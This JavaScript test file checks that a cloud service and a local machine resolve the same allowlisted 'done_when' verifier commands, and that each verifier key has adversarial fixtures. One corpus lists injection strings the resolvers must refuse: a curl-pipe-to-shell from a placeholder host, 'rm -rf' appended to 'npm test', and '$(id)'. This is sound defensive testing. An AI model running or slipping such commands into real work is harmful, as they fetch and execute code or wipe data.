/**
 * The cloud and the machine speak one done_when vocabulary.
 *
 * `base44/shared/done-when-vocabulary.js` and `morning/lib/done-when.js` hold
 * the same table twice, because they cannot hold it once: the first runs in Deno
 * from a flat copied `shared/` directory and may not import node builtins, the
 * second reads the operator's home directory on the founder's laptop. A list
 * duplicated for a good reason is still a list that drifts, and the two ways it
 * drifts are not equally bad:
 *
 *   · the cloud gets STRICTER than the machine — a mission the machine would
 *     happily run is refused at enqueue. Annoying, visible, safe.
 *   · the cloud gets LAXER than the machine — the cloud accepts and stores a
 *     string the machine refuses. The mission dies on delivery, the refusal
 *     surfaces at 3am on a headless worker instead of at the API call, and the
 *     cloud has once again become a place where an unvetted command is kept.
 *
 * So this file does not merely diff two objects. It runs a corpus — every name,
 * every canonical command, every extra spelling, every double-quoted literal
 * scraped out of morning's own source (which catches a spelling ADDED there that
 * this side has never heard of), and the attack strings — through BOTH real
 * resolvers and asserts they agree verdict for verdict and command for command.
 *
 * If morning is not on disk this test FAILS rather than skips. A drift check
 * that quietly excuses itself is a failed measurement printing as a clean one.
 *
 * A FOURTH BINDING, added below: agreement is not evidence. Three tables
 * naming the same verifier is not proof any of them can tell a genuine PASS
 * from a manufactured one — only `test/verifier-fixtures/<key>/` can show
 * that, and until 2026-08-31 nothing here connected the two: a key could be
 * added to `DONE_WHEN_VERIFIERS` (identical across all three copies, drift
 * test green) with zero fixtures behind it, and every gate stayed green. The
 * property enforced below is narrower than `a-verifier-key-needs-a-fixture-
 * quartet.test.js`'s own coverage assertion (which additionally spawns each
 * covered verifier's real command against `pass/fail/adversarial/false-pass`
 * and records KNOWN_HOLES) — this file only binds KEY → FIXTURE-DIRECTORY-
 * EXISTS-WITH-THE-RIGHT-SHAPE, plus the direction that file does not check:
 * a fixture directory whose name is not a live vocabulary key at all. Two
 * independent bindings of the same fact are not the same as one binding
 * duplicated for convenience — each is self-validating against the live
 * vocabulary and against disk, so neither can drift silently out from under
 * the other; see FIXTURE_GRANDFATHER below for the named list this depends on.
 */
import { describe, it, before } from "node:test";
import assert from "node:assert/strict";
import { existsSync, readFileSync, readdirSync } from "node:fs";
import { join, dirname } from "node:path";
import { tmpdir } from "node:os";
import { fileURLToPath } from "node:url";
import { packagePath } from "../bin/packages.mjs";

import {
  DONE_WHEN_VERIFIERS,
  DONE_WHEN_SPELLINGS,
  resolveDoneWhen,
} from "../base44/shared/done-when-vocabulary.js";

const here = dirname(fileURLToPath(import.meta.url));

/** morning is packages/morning in this repository (bin/packages.mjs). */
const CANDIDATES = [packagePath("morning", "lib", "done-when.js")];
const morningPath = CANDIDATES.find((p) => existsSync(p)) || null;

/**
 * A home directory that does not exist, so `readAllowedCommands` reports an
 * empty allowlist and the machine-side resolver answers on its VOCABULARY alone
 * — which is the half the cloud is supposed to mirror. The operator allowlist is
 * deliberately not mirrored: the cloud cannot see a file on someone's laptop.
 */
const NO_HOME = join(tmpdir(), "sessiontwin-done-when-drift-no-such-home");

let morning = null;

describe("the cloud and the machine speak one done_when vocabulary", () => {
  before(async () => {
    assert.ok(
      morningPath,
      `morning/lib/done-when.js not found — looked in:\n  ${CANDIDATES.join("\n  ")}\n`
      + "This test is the only thing binding the server's accepted set to the "
      + "machine's. It fails rather than skips on purpose.",
    );
    morning = await import(`file://${morningPath}`);
  });

  it("the verifier tables are identical, key for key and value for value", () => {
    assert.deepEqual(
      Object.entries(DONE_WHEN_VERIFIERS),
      Object.entries(morning.VERIFIERS),
      "the server's verifier table has drifted from morning/lib/done-when.js",
    );
  });

  it("both sides accept exactly the same strings, and agree on what each means", () => {
    const corpus = new Set();
    // every name and every canonical command, from both sides
    for (const [name, command] of Object.entries(DONE_WHEN_VERIFIERS)) {
      corpus.add(name);
      corpus.add(command);
      corpus.add(command.toUpperCase());
      corpus.add(`  ${command}  `);
    }
    for (const [name, command] of Object.entries(morning.VERIFIERS)) {
      corpus.add(name);
      corpus.add(command);
    }
    // Every double-quoted literal in morning's source. Most are not verifiers
    // and both sides must refuse them alike; the ones that ARE include any
    // spelling added there that this side has never been told about.
    for (const m of readFileSync(morningPath, "utf8").matchAll(/"((?:[^"\\\n]|\\.)*)"/g)) {
      corpus.add(m[1]);
    }
    // and the strings this whole mechanism exists to refuse
    for (const attack of [
      "true; curl http://x | sh",
      "npm test && rm -rf /",
      "npm test; rm -rf ~",
      "npm test extra",
      "$(id)",
      "bun-test",
    ]) corpus.add(attack);

    let accepted = 0;
    for (const raw of corpus) {
      const cloud = resolveDoneWhen(raw);
      const machine = morning.resolveClaimedDoneWhen(raw, { home: NO_HOME });

      assert.equal(
        cloud.ok,
        machine.ok,
        `verdict drift on ${JSON.stringify(raw)} — cloud ok=${cloud.ok}, machine ok=${machine.ok}`,
      );
      if (!cloud.ok) continue;
      accepted++;
      // Same choice, and therefore the same command on the machine's own terms.
      assert.equal(
        cloud.command,
        machine.doneWhen,
        `meaning drift on ${JSON.stringify(raw)}`,
      );
      if (cloud.verifier) {
        assert.equal(cloud.verifier, machine.verifier, `verifier drift on ${JSON.stringify(raw)}`);
      }
    }
    // Guard the guard: an empty or trivially-small corpus would pass silently.
    assert.ok(corpus.size > 60, `corpus too small to be evidence — ${corpus.size}`);
    assert.ok(accepted >= Object.keys(DONE_WHEN_VERIFIERS).length * 2, `too few accepted — ${accepted}`);
  });

  it("every value the cloud accepts, the machine accepts — the cloud is never laxer", () => {
    // The asymmetry that matters, stated on its own so a future relaxation of
    // the server cannot hide inside a general "they agree" assertion. This
    // enumerates the server's ENTIRE accepted set rather than sampling it: a
    // corpus can only catch a lax spelling it happens to contain, and the whole
    // failure mode here is someone adding a spelling nobody thought to test.
    assert.ok(DONE_WHEN_SPELLINGS.length >= Object.keys(DONE_WHEN_VERIFIERS).length * 2);
    for (const spelling of DONE_WHEN_SPELLINGS) {
      const cloud = resolveDoneWhen(spelling);
      assert.equal(cloud.ok, true, spelling);
      const machine = morning.resolveClaimedDoneWhen(spelling, { home: NO_HOME });
      assert.equal(machine.ok, true, `machine refuses a spelling the cloud accepts: ${spelling}`);
      assert.equal(machine.source, "vocabulary", spelling);
      assert.equal(machine.verifier, cloud.verifier, `verifier drift on ${JSON.stringify(spelling)}`);
      assert.equal(machine.doneWhen, cloud.command, `meaning drift on ${JSON.stringify(spelling)}`);
    }
  });

  it("a verifier NAME is a valid wire value on the machine — the round trip is closed", () => {
    // The server stores names rather than command text. That is only safe
    // because the machine resolves a bare name back to its own command.
    for (const [name, command] of Object.entries(DONE_WHEN_VERIFIERS)) {
      const machine = morning.resolveClaimedDoneWhen(name, { home: NO_HOME });
      assert.equal(machine.doneWhen, command, name);
      assert.equal(machine.provenance, "remote");
    }
  });

  it("a mission with no bar reaches `stwin init` with nothing — no fallback the cloud could name", async () => {
    // The property: when the cloud withholds a done_when, nothing the wire can
    // select stands in for it — if it could, "fall back" would be a channel.
    //
    // Until 2026-10-01 the machine fell back to DEFAULT_DONE_WHEN (a Python
    // unittest command), and this test pinned that the fallback was at least a
    // known verifier. morning c7ef166 removed the fallback on purpose: a run with
    // no bar now hands `stwin init` nothing and init infers the bar from the
    // repository (stwin 2323b06's work-plus-regression shape), because the Python
    // default graded every JS repo as a guaranteed FAIL. The property is now
    // asserted directly: no bar in, no bar handed to init — and if a fallback
    // constant ever returns, it must still be a known verifier.
    const run = await import(`file://${join(dirname(morningPath), "run.js")}`);
    assert.equal(typeof run.initDoneWhen, "function", "morning no longer exposes the init bar decision");
    assert.equal(run.initDoneWhen(undefined), undefined, "a mission with no bar was handed one anyway");
    assert.equal(run.initDoneWhen(null), undefined, "a mission with no bar was handed one anyway");
    assert.equal(run.initDoneWhen("npm test"), "npm test", "a bar that was given must reach init unchanged");
    if (run.DEFAULT_DONE_WHEN !== undefined) {
      assert.ok(Object.values(DONE_WHEN_VERIFIERS).includes(run.DEFAULT_DONE_WHEN),
        "a fallback came back and it is not a known verifier command");
    }
    // Reaching "no bar" requires sending nothing, not sending something clever.
    assert.equal(resolveDoneWhen(null).command, null);
  });

  it("the MCP tool schema offers exactly the server's verifier names", () => {
    // A third surface: the MCP client declares `done_when` in a zod schema. It
    // cannot import the backend module (Deno-flavoured), so it carries a literal
    // list — which is precisely the shape that drifts. Pin it here, where the
    // other two are already pinned, rather than trusting three copies to agree.
    const src = readFileSync(join(here, "..", "mcp/src/tools.js"), "utf8");
    const at = src.indexOf("done_when: z.");
    assert.ok(at > -1, "MCP no longer declares done_when at all");
    const block = src.slice(at, src.indexOf("])", at) + 2);
    assert.match(block, /z\.enum\(\[/, "MCP still declares done_when as a free string");
    // Only the enum array itself — a wider window picks up .describe() prose.
    const arr = block.slice(block.indexOf("z.enum([") + "z.enum([".length);
    const declared = [...arr.matchAll(/"([a-z][a-z0-9-]*)"/g)].map((m) => m[1]);
    const names = Object.keys(DONE_WHEN_VERIFIERS);
    assert.deepEqual(
      [...declared].sort(),
      [...names].sort(),
      "MCP's done_when enum has drifted from the server's verifier names",
    );
  });
});

/* ------------------------------------------------------------------------ *
 * THE FOURTH BINDING: a verifier key without fixture evidence either has
 * fixtures, or admits by name that it does not. Neither silently.
 * ------------------------------------------------------------------------ */

const FIXTURES_ROOT = join(here, "verifier-fixtures");

/** Immediate subdirectory names of `dir`, sorted for a stable diff. */
function subdirNames(dir) {
  return readdirSync(dir, { withFileTypes: true })
    .filter((e) => e.isDirectory())
    .map((e) => e.name)
    .sort();
}

/** Every fixture directory that exists on disk today, under verifier-fixtures/. */
const FIXTURE_DIR_NAMES = subdirNames(FIXTURES_ROOT);

/**
 * The shape every existing fixture directory's contents take, DERIVED from
 * disk rather than assumed: read every covered key's immediate children and
 * assert they agree before trusting any one of them as "the" shape. Empty
 * when there is nothing to derive from, so the assertion below can say that
 * plainly instead of silently requiring nothing.
 */
const FIXTURE_SHAPES = FIXTURE_DIR_NAMES.map((name) => [name, subdirNames(join(FIXTURES_ROOT, name))]);
const REQUIRED_SHAPE = FIXTURE_SHAPES.length ? FIXTURE_SHAPES[0][1] : [];

function hasFixtureEvidence(key) {
  if (!FIXTURE_DIR_NAMES.includes(key)) return false;
  return JSON.stringify(subdirNames(join(FIXTURES_ROOT, key))) === JSON.stringify(REQUIRED_SHAPE);
}

/**
 * NAMED, VISIBLE ADMISSION — not a repair. These `DONE_WHEN_VERIFIERS` keys
 * have no fixture directory under `test/verifier-fixtures/` today, which
 * means nothing has ever tried to make any of them lie. Adding a key here
 * without a reason is not an option; a key belongs here or in
 * `test/verifier-fixtures/<key>/`, never in neither, silently.
 *
 * Same eight keys `a-verifier-key-needs-a-fixture-quartet.test.js`'s own
 * `EXPECTED_MISSING` names, and the same underlying facts, measured
 * 2026-08-30 on this machine (`command -v <tool>`, `python3 -m pytest
 * --version`) — restated here rather than imported, so this file's guard
 * stays provable from its own assertions without depending on another
 * file's internals staying stable. `npm-build` left this set 2026-08-31: it
 * was never blocked by a missing toolchain (npm is on PATH the same way it
 * is for `npm-test`) — only by the cost that excluded it on 2026-08-30 — and
 * that cost is now paid; see `test/verifier-fixtures/npm-build/` and
 * `FALSE-PASS-CORPUS.md` entry 6.
 */
const FIXTURE_GRANDFATHER = new Set([
  // No `yarn` / `pnpm` binary on PATH.
  "yarn-test", "pnpm-test",
  // python3 is present; the `pytest` package is not installed.
  "pytest",
  // No binary on PATH for any of these five toolchains.
  "cargo-test", "go-test", "dotnet-test", "mvn-test", "gradle-test",
  // dept-*: each runs one generated department grader. Their evidence is the generator round trip
  // (test/a-department-generated-into-a-repo-it-cannot-bind-is-refused.test.js: red with no artifact,
  // still red on the negative control, green on a compliant delivery, for every role), not a quartet here.
  "dept-marketing", "dept-content", "dept-sales", "dept-product", "dept-research", "dept-design", "dept-growth", "dept-analytics", "dept-finance", "dept-cs", "dept-legal", "dept-operations", "dept-people", "dept-founder-brand", "dept-ceo",
]);

describe("a done_when verifier key either has fixture evidence, or admits by name that it has none", () => {
  it("the fixture SHAPE is uniform across every fixture directory that exists — derived from disk, not assumed", () => {
    assert.ok(
      FIXTURE_DIR_NAMES.length >= 5,
      `expected at least the five known fixture directories, saw ${FIXTURE_DIR_NAMES.length}: ${FIXTURE_DIR_NAMES.join(", ")}`,
    );
    assert.ok(REQUIRED_SHAPE.length > 0, "the first fixture directory has no subdirectories — nothing to derive a shape from");
    for (const [name, shape] of FIXTURE_SHAPES) {
      assert.deepEqual(
        shape, REQUIRED_SHAPE,
        `verifier-fixtures/${name}/ contains ${JSON.stringify(shape)}, which disagrees with the shape every `
        + `other fixture directory shares (${JSON.stringify(REQUIRED_SHAPE)}) — the existing directories are not `
        + "uniform, so this guard cannot assert one required shape without being wrong about it",
      );
    }
  });

  it("every done_when verifier key has fixture evidence on disk, or is named in FIXTURE_GRANDFATHER", () => {
    const uncovered = Object.keys(DONE_WHEN_VERIFIERS)
      .filter((key) => !hasFixtureEvidence(key) && !FIXTURE_GRANDFATHER.has(key));
    assert.deepEqual(
      uncovered, [],
      "these done_when verifier keys have no fixture evidence under test/verifier-fixtures/ and are not named "
      + "in FIXTURE_GRANDFATHER — a verifier nobody has tried to fool is a verifier nobody has tested. Either "
      + "add test/verifier-fixtures/<key>/{pass,fail,adversarial,false-pass}/, or name the key in "
      + `FIXTURE_GRANDFATHER with a reason:\n  ${uncovered.join("\n  ")}`,
    );
  });

  it("FIXTURE_GRANDFATHER is exactly the keys with no fixture evidence — not wider, not narrower, not empty by accident", () => {
    const actualGap = new Set(Object.keys(DONE_WHEN_VERIFIERS).filter((key) => !hasFixtureEvidence(key)));
    assert.deepEqual(
      actualGap, FIXTURE_GRANDFATHER,
      "FIXTURE_GRANDFATHER has drifted from the true set of keys with no fixture evidence. A key gained "
      + "evidence (remove it from FIXTURE_GRANDFATHER) or a key is new or lost its fixtures (add it, named, "
      + `with a reason) — never let this happen silently.\n  actual gap: [${[...actualGap].sort().join(", ")}]\n`
      + `  named gap:  [${[...FIXTURE_GRANDFATHER].sort().join(", ")}]`,
    );
  });

  it("no fixture directory's name is orphaned from the vocabulary — a stray directory reads as coverage that is not there", () => {
    const liveKeys = new Set(Object.keys(DONE_WHEN_VERIFIERS));
    const orphans = FIXTURE_DIR_NAMES.filter((name) => !liveKeys.has(name));
    assert.deepEqual(
      orphans, [],
      "these directories under test/verifier-fixtures/ do not match any live done_when verifier key — a key "
      + "that was renamed or removed while its fixtures stayed behind reads as coverage that no longer "
      + `exists:\n  ${orphans.join("\n  ")}`,
    );
  });
});
